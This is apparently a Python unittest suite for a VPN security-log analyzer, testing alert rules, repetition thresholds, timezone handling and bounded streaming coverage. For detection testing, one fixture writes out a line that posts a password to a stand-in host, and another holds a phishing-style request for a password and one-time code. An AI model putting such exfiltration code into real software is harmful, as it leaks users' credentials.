"""Source-linked log rules and bounded streaming coverage, without inference."""

from datetime import datetime, timedelta, timezone
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

from ai_engine import file_analyzer, security_log
from ai_engine.analysis_policy import AnalysisBudgetExceeded


def event(name, *, at="2026-01-01T00:00:00Z", user="alice", country="GB", action="ALLOW", source_ip="10.20.0.5"):
    return (
        f'{at} event={name} severity=WARN user={user} source_ip={source_ip} '
        f'source_country={country} action={action} message="Recorded VPN activity"\n'
    )


def timed_events(name, count, *, interval=1):
    start = datetime(2026, 1, 1, tzinfo=timezone.utc)
    return "".join(event(name, at=(start + timedelta(seconds=index * interval)).isoformat())
                   for index in range(count))


def rules(result):
    return {finding["rule_id"] for finding in result["findings"]}


class SecurityLogRuleTests(unittest.TestCase):
    def test_event_name_separator_aliases_map_to_same_rule_and_preserve_stable_source_linkage(self):
        names = ["DNS_TUNNELING", "dns_tunneling", "DNS-TUNNELING", "dns tunneling", " DNS_TUNNELING "]
        for name in names:
            with self.subTest(name=name):
                text = event("DNS_TUNNELING").replace("event=DNS_TUNNELING", f'event="{name}"')
                result = security_log.analyze_security_log_text(text)
                self.assertEqual(result["parsed_event_count"], 1)
                self.assertEqual(result["event_counts"], {"DNS_TUNNELING": 1})
                self.assertEqual(rules(result), {"vpn.recorded_dns_tunneling_alert"})
                finding = result["findings"][0]
                self.assertEqual(finding["source_events"][0]["event"], "DNS_TUNNELING")
                self.assertEqual(finding["source_lines"], [1])
                self.assertEqual(finding["id"], security_log.analyze_security_log_text(text)["findings"][0]["id"])

    def test_alert_rule_severity_is_separate_from_recorded_gateway_label(self):
        mappings = {
            "DNS_TUNNELING": "High", "MFA_BYPASS_ATTEMPT": "High",
            "NETWORK_SCAN": "Medium", "BRUTE_FORCE": "Medium",
            "LATERAL_MOVEMENT": "High", "DATA_EXFILTRATION": "Critical",
            "SESSION_HIJACK": "Critical", "UNAUTHORIZED_ACCESS": "High",
        }
        for name, expected in mappings.items():
            with self.subTest(name=name):
                text = event(name).replace("severity=WARN", "severity=CRITICAL")
                result = security_log.analyze_security_log_text(text)
                self.assertEqual(len(result["findings"]), 1)
                finding = result["findings"][0]
                self.assertEqual(finding["severity"], expected)
                self.assertEqual(finding["recorded_severity"], ["CRITICAL"])
                self.assertFalse(finding["independent_observation"])

    def test_severity_label_alone_does_not_manufacture_an_alert_rule(self):
        text = "".join(event(name).replace("severity=WARN", "severity=CRITICAL")
                       for name in ["AUTH_SUCCESS", "KEEPALIVE", "CUSTOM_VENDOR_EVENT"])
        result = security_log.analyze_security_log_text(text)
        self.assertEqual(result["parsed_event_count"], 3)
        self.assertEqual(result["severity_counts"], {"CRITICAL": 3})
        self.assertEqual(result["findings"], [])

    def test_account_lockout_alert_is_retained_without_claiming_attack_support(self):
        text = event("ACCOUNT_LOCKOUT").replace("severity=WARN", "severity=HIGH")
        result = security_log.analyze_security_log_text(text)
        self.assertEqual(result["parsed_event_count"], 1)
        self.assertEqual(rules(result), {"vpn.recorded_account_lockout_alert"})
        finding = result["findings"][0]
        self.assertEqual(finding["severity"], "Medium")
        self.assertEqual(finding["recorded_severity"], ["HIGH"])
        self.assertEqual(finding["source_lines"], [1])
        self.assertEqual(finding["source_events"][0]["event"], "ACCOUNT_LOCKOUT")
        self.assertFalse(security_log.log_finding_supports_threat(finding))

    def test_bounded_samples_retain_usable_attack_context_from_middle_of_group(self):
        for total in (7, 101):
            with self.subTest(events=total):
                middle = total // 2
                text = "".join(
                    event("DATA_EXFILTRATION", source_ip="10.20.0.5" if index == middle else "unknown")
                    .replace("severity=WARN", "severity=CRITICAL" if index == middle else "severity=INFO")
                    for index in range(total)
                )
                result = security_log.analyze_security_log_text(text)
                finding = result["findings"][0]
                self.assertEqual(result["finding_count"], 1)
                self.assertEqual(finding["occurrences"], total)
                self.assertLessEqual(len(finding["source_events"]), 6)
                self.assertLessEqual(len(finding["source_lines"]), 100)
                self.assertIn(middle + 1, finding["source_lines"])
                self.assertTrue(any(item["source_line"] == middle + 1 for item in finding["source_events"]))
                self.assertTrue(security_log.log_finding_supports_threat(finding))
                self.assertTrue(finding["threat_support"])
                self.assertEqual(finding["recorded_severity"], ["CRITICAL", "INFO"])
                self.assertEqual(result["highest_observed_severity"], "Critical")
                self.assertEqual(
                    finding["id"], security_log.analyze_security_log_text(text)["findings"][0]["id"],
                )

                unsupported = security_log.analyze_security_log_text(text.replace("source_ip=10.20.0.5", "source_ip=unknown"))
                self.assertFalse(unsupported["findings"][0]["threat_support"])
                self.assertEqual(unsupported["highest_observed_severity"], "Critical")

    def test_recorded_alerts_are_source_observations_and_benign_events_do_not_match(self):
        names = ["IMPOSSIBLE_TRAVEL", "GEO_ANOMALY", "MFA_BYPASS_ATTEMPT", "DNS_TUNNELING",
                 "NETWORK_SCAN", "LATERAL_MOVEMENT", "BRUTE_FORCE", "DATA_EXFILTRATION",
                 "SESSION_HIJACK", "UNUSUAL_ACCESS", "UNAUTHORIZED_ACCESS", "ACCESS_ANOMALY",
                 "NEW_COUNTRY_LOGIN", "CONCURRENT_SESSION"]
        text = "".join(event(name) for name in names)
        result = security_log.analyze_security_log_text(text)
        self.assertEqual(result["status"], "completed")
        self.assertEqual(result["finding_count"], len(names))
        self.assertEqual({item["source_line_start"] for item in result["findings"]}, set(range(1, len(names) + 1)))
        for finding in result["findings"]:
            self.assertEqual(finding["observation_scope"], "reported_security_log_signal")
            self.assertFalse(finding["independent_observation"])
            self.assertEqual(finding["recorded_severity"], ["WARN"])
            self.assertTrue(finding["explanation"])
        benign = security_log.analyze_security_log_text("".join(event(name) for name in (
            "AUTH_SUCCESS", "KEEPALIVE", "AUTH_FAILURE", "CONFIG_CHANGE", "SESSION_TERMINATED",
        )))
        self.assertEqual(benign["findings"], [])
        self.assertEqual(benign["status"], "completed")

    def test_repetition_thresholds_require_time_window_and_matching_identity(self):
        cases = [
            ("AUTH_FAILURE", 5, {"vpn.repeated_auth_failure_by_user", "vpn.repeated_auth_failure_by_source_ip"}),
            ("MFA_FAILURE", 3, {"vpn.repeated_mfa_failure_by_user", "vpn.repeated_mfa_failure_by_source_ip"}),
            ("CONFIG_CHANGE", 4, {"vpn.repeated_config_changes"}),
            ("SESSION_TERMINATED", 5, {"vpn.repeated_session_terminations"}),
        ]
        for name, threshold, expected in cases:
            with self.subTest(name=name):
                self.assertEqual(rules(security_log.analyze_security_log_text(timed_events(name, threshold - 1))), set())
                matching = security_log.analyze_security_log_text(timed_events(name, threshold))
                self.assertEqual(rules(matching), expected)
                self.assertTrue(all(item["occurrences"] == threshold for item in matching["findings"]))
                outside = security_log.analyze_security_log_text(timed_events(name, threshold, interval=301))
                self.assertEqual(outside["findings"], [])

    def test_densest_window_orders_timestamps_and_normalizes_timezones(self):
        timestamps = ["2026-01-01T00:05:00Z", "2026-01-01T05:30:00+05:30",
                      "2026-01-01T00:02:00Z", "2025-12-31T19:03:00-05:00", "2026-01-01T00:04:00+00:00"]
        result = security_log.analyze_security_log_text("".join(event("AUTH_FAILURE", at=value) for value in timestamps))
        self.assertEqual(len(result["findings"]), 2)
        self.assertTrue(result["coverage"]["time_correlation_complete"])
        self.assertEqual(result["findings"][0]["source_lines"], [1, 2, 3, 4, 5])

    def test_repeated_failures_require_shared_user_or_source_ip(self):
        unrelated = "".join(event("AUTH_FAILURE", user=f"user-{index}", source_ip=f"10.0.0.{index}")
                            for index in range(5))
        self.assertEqual(security_log.analyze_security_log_text(unrelated)["findings"], [])
        same_user = "".join(event("AUTH_FAILURE", source_ip=f"10.0.0.{index}") for index in range(5))
        self.assertEqual(rules(security_log.analyze_security_log_text(same_user)), {"vpn.repeated_auth_failure_by_user"})

    def test_country_change_uses_only_successful_allowed_logins_within_thirty_minutes(self):
        start = event("AUTH_SUCCESS", country="GB")
        for name, action, at, expected in [
            ("LOGIN_SUCCESS", "ALLOW", "2026-01-01T00:30:00Z", True),
            ("SESSION_START", "SUCCESS", "2026-01-01T00:10:00Z", True),
            ("AUTH_SUCCESS", "DENY", "2026-01-01T00:10:00Z", False),
            ("AUTH_FAILURE", "ALLOW", "2026-01-01T00:10:00Z", False),
            ("AUTH_SUCCESS", "ALLOW", "2026-01-01T00:30:01Z", False),
        ]:
            with self.subTest(name=name, action=action, at=at):
                result = security_log.analyze_security_log_text(start + event(name, country="IN", action=action, at=at))
                self.assertEqual("vpn.successful_login_country_change" in rules(result), expected)
                if expected:
                    self.assertIn("not measured travel distance", result["findings"][0]["explanation"])

    def test_unusable_timestamps_make_correlation_partial_but_keep_recorded_alerts(self):
        for at, key, note in [
            ("not-a-time", "invalid_timestamp_count", "invalid timestamps"),
            ("2026-01-01T00:00:00", "missing_timezone_count", "lacked timezone"),
        ]:
            with self.subTest(at=at):
                # A key=value timestamp also exercises logs without a leading timestamp.
                text = "".join(event(name, at=f"timestamp={at}") for name in
                               ["IMPOSSIBLE_TRAVEL", *(["AUTH_FAILURE"] * 5)])
                result = security_log.analyze_security_log_text(text)
                self.assertEqual(result["status"], "partial")
                self.assertEqual(result["coverage"][key], 6)
                self.assertFalse(result["coverage"]["time_correlation_complete"])
                self.assertFalse(result["coverage"]["parser_complete"])
                self.assertEqual(rules(result), {"vpn.recorded_impossible_travel_alert"})
                self.assertTrue(any(note in item for item in result["limitations"]))
                self.assertFalse(result["model_summary"]["coverage_complete"])

    def test_stream_boundaries_preserve_unicode_line_numbers_provenance_and_stable_ids(self):
        text = '\ufeff# Gateway export\r\n' + event("IMPOSSIBLE_TRAVEL", user="álîce").rstrip("\n")
        info = {"filename": "vpn.log", "sha256": "a" * 64}
        expected = security_log.analyze_security_log_text(text, info)
        scanner = security_log.SecurityLogScanner(info)
        for character in text:
            scanner.feed(character)
        actual = scanner.finish(bytes_inspected=len(text.encode()), source_size_bytes=len(text.encode()), scan_complete=True)
        self.assertEqual(actual, expected)
        self.assertEqual(actual["ignored_line_count"], 1)
        finding = actual["findings"][0]
        self.assertEqual(finding["source_lines"], [2])
        self.assertEqual(finding["source_events"][0]["user"], "álîce")
        self.assertEqual(finding["provenance"][0]["file_sha256"], info["sha256"])
        self.assertEqual(finding["provenance"][0]["file_name"], "vpn.log")
        changed = security_log.analyze_security_log_text(text, {**info, "sha256": "b" * 64})
        self.assertNotEqual(changed["findings"][0]["id"], finding["id"])
        self.assertEqual(scanner.finish(bytes_inspected=len(text.encode()), source_size_bytes=len(text.encode()), scan_complete=True), actual)
        with self.assertRaises(ValueError):
            scanner.feed("more")

    def test_oversized_line_split_across_chunks_does_not_consume_next_event(self):
        with patch.object(security_log, "MAX_LOG_LINE_CHARS", 256):
            scanner = security_log.SecurityLogScanner()
            scanner.feed("x" * 200)
            scanner.feed("x" * 200)
            scanner.feed("tail\n" + event("IMPOSSIBLE_TRAVEL"))
            result = scanner.finish(bytes_inspected=600, source_size_bytes=600, scan_complete=True)
        self.assertEqual(result["lines_total"], 2)
        self.assertEqual(result["unparsed_line_count"], 1)
        self.assertEqual(result["findings"][0]["source_lines"], [2])
        self.assertEqual(result["status"], "partial")
        self.assertTrue(any("line-length limit" in item for item in result["limitations"]))

    def test_event_and_finding_limits_preserve_counts_and_explicit_partial_coverage(self):
        text = event("IMPOSSIBLE_TRAVEL") + event("DNS_TUNNELING") + event("GEO_ANOMALY")
        with patch.object(security_log, "MAX_LOG_EVENTS", 2):
            result = security_log.analyze_security_log_text(text)
        self.assertEqual(result["parsed_event_count"], 3)
        self.assertEqual(sum(result["event_counts"].values()), 3)
        self.assertEqual(result["coverage"]["events_evaluated"], 2)
        self.assertEqual(result["finding_count"], 2)
        self.assertEqual(result["status"], "partial")
        with patch.object(security_log, "MAX_LOG_FINDINGS", 1):
            result = security_log.analyze_security_log_text(text)
        self.assertEqual(result["finding_count"], 1)
        self.assertEqual(result["status"], "partial")
        self.assertTrue(any("finding retention limit" in item for item in result["limitations"]))

    def test_deadline_keeps_completed_findings_and_marks_remaining_rules_partial(self):
        scanner = security_log.SecurityLogScanner()
        scanner.feed(event("IMPOSSIBLE_TRAVEL") + event("DNS_TUNNELING"))

        def deadline():
            if scanner._findings:
                raise AnalysisBudgetExceeded("Synthetic exhausted budget")

        with patch.object(security_log, "check_analysis_budget", side_effect=deadline):
            result = scanner.finish(bytes_inspected=400, source_size_bytes=400, scan_complete=True)
        self.assertEqual(result["finding_count"], 1)
        self.assertEqual(result["status"], "partial")
        self.assertFalse(result["coverage"]["time_correlation_complete"])
        self.assertTrue(any("deadline" in item for item in result["limitations"]))

    def test_decode_and_byte_limits_are_not_complete_scans(self):
        scanner = security_log.SecurityLogScanner()
        scanner.feed(event("IMPOSSIBLE_TRAVEL") + "\ufffd\n")
        result = scanner.finish(bytes_inspected=200, source_size_bytes=400, scan_complete=False, decoding_complete=False)
        self.assertEqual(result["finding_count"], 1)
        self.assertEqual(result["status"], "partial")
        self.assertFalse(result["coverage"]["scan_complete"])
        self.assertFalse(result["coverage"]["decoding_complete"])
        self.assertTrue(any("Malformed character" in item for item in result["limitations"]))


class SecurityLogFileIntegrationTests(unittest.TestCase):
    def test_log_extension_without_structured_events_preserves_generic_static_inspection(self):
        cases = [
            ("ordinary", 'verification message: "sample"', False),
            ("credential", "password = 'review'; requests.post('https://example.invalid', data=password)", True),
        ]
        with tempfile.TemporaryDirectory(prefix="securechat-unstructured-log-") as directory:
            for name, text, suspicious in cases:
                with self.subTest(name=name):
                    source = Path(directory, name + ".log")
                    source.write_bytes(text.encode())
                    result = file_analyzer.analyze_file(str(source))
                    self.assertNotIn("log_analysis", result)
                    self.assertEqual(result["analysis_status"], "analyzed")
                    self.assertTrue(result["security_analysis"]["text_stream_scan_performed"])
                    self.assertTrue(result["security_analysis"]["text_stream_scan_complete"])
                    self.assertEqual(bool(result["security_analysis"]["suspicious_indicators"]), suspicious)
                    self.assertEqual(result["content_extraction"]["static_inspection_status"], "complete")

    def test_content_recognition_ignores_octet_stream_label_and_scans_real_chunks(self):
        payload = event("IMPOSSIBLE_TRAVEL", user="álîce").encode("utf-8")
        with tempfile.TemporaryDirectory(prefix="securechat-log-stream-") as directory:
            for suffix in (".log", ".txt", ".blob"):
                with self.subTest(suffix=suffix):
                    source = Path(directory, "opaque" + suffix)
                    source.write_bytes(payload)
                    with patch.object(file_analyzer.mimetypes, "guess_type", return_value=(None, None)), \
                         patch.object(file_analyzer, "TEXT_INSPECTION_CHUNK_BYTES", 7):
                        result = file_analyzer.analyze_file(str(source), display_filename="uploaded-vpn.log")
                    self.assertEqual(result["file_info"]["declared_mime_type"], "application/octet-stream")
                    self.assertEqual(result["log_analysis"]["status"], "completed")
                    self.assertFalse(result["security_analysis"]["text_stream_scan_performed"])
                    self.assertFalse(result["security_analysis"]["text_stream_scan_complete"])
                    self.assertTrue(result["security_analysis"]["security_log_scan_complete"])
                    self.assertEqual(result["log_analysis"]["coverage"]["bytes_inspected"], len(payload))
                    self.assertEqual(result["log_analysis"]["coverage"]["characters_inspected"], len(payload.decode()))
                    self.assertGreater(result["content_extraction"]["chunks_processed"], 1)
                    finding = result["normalized_findings"][0]
                    self.assertEqual(finding["source_events"][0]["user"], "álîce")
                    self.assertEqual(finding["provenance"][0]["file_name"], "uploaded-vpn.log")
                    self.assertEqual(finding["provenance"][0]["file_sha256"], result["file_info"]["sha256"])

    def test_mixed_log_discloses_unparsed_content_and_omitted_generic_text_checks(self):
        text = event("IMPOSSIBLE_TRAVEL") + "Send your current password and one-time code immediately.\n"
        with tempfile.TemporaryDirectory(prefix="securechat-log-mixed-") as directory:
            source = Path(directory, "mixed.log")
            source.write_bytes(text.encode("utf-8"))
            result = file_analyzer.analyze_file(str(source))
        self.assertEqual(result["log_analysis"]["unparsed_line_count"], 1)
        self.assertEqual(result["analysis_status"], "partial")
        self.assertFalse(result["security_analysis"]["generic_text_static_analysis_performed"])
        self.assertEqual(result["content_extraction"]["static_inspection_status"], "security_log_rules_only")
        self.assertIn("including on unparsed lines", result["content_extraction"]["limitation"])
        self.assertIn("not run in log mode", result["security_analysis"]["message"])
        self.assertEqual(len(result["normalized_findings"]), 1)

    def test_stream_byte_limit_reports_uninspected_suffix_and_preserves_prefix_findings(self):
        first = event("IMPOSSIBLE_TRAVEL")
        text = first + event("DNS_TUNNELING")
        with tempfile.TemporaryDirectory(prefix="securechat-log-limit-") as directory:
            source = Path(directory, "limited.log")
            source.write_bytes(text.encode("utf-8"))
            with patch.object(file_analyzer, "MAX_TEXT_FILE_BYTES", len(first.encode())):
                result = file_analyzer.analyze_file(str(source))
        self.assertEqual(result["analysis_status"], "partial")
        self.assertEqual(result["log_analysis"]["finding_count"], 1)
        self.assertFalse(result["log_analysis"]["coverage"]["scan_complete"])
        self.assertEqual(result["content_extraction"]["omitted_bytes"], len(text.encode()) - len(first.encode()))


if __name__ == "__main__":
    unittest.main()
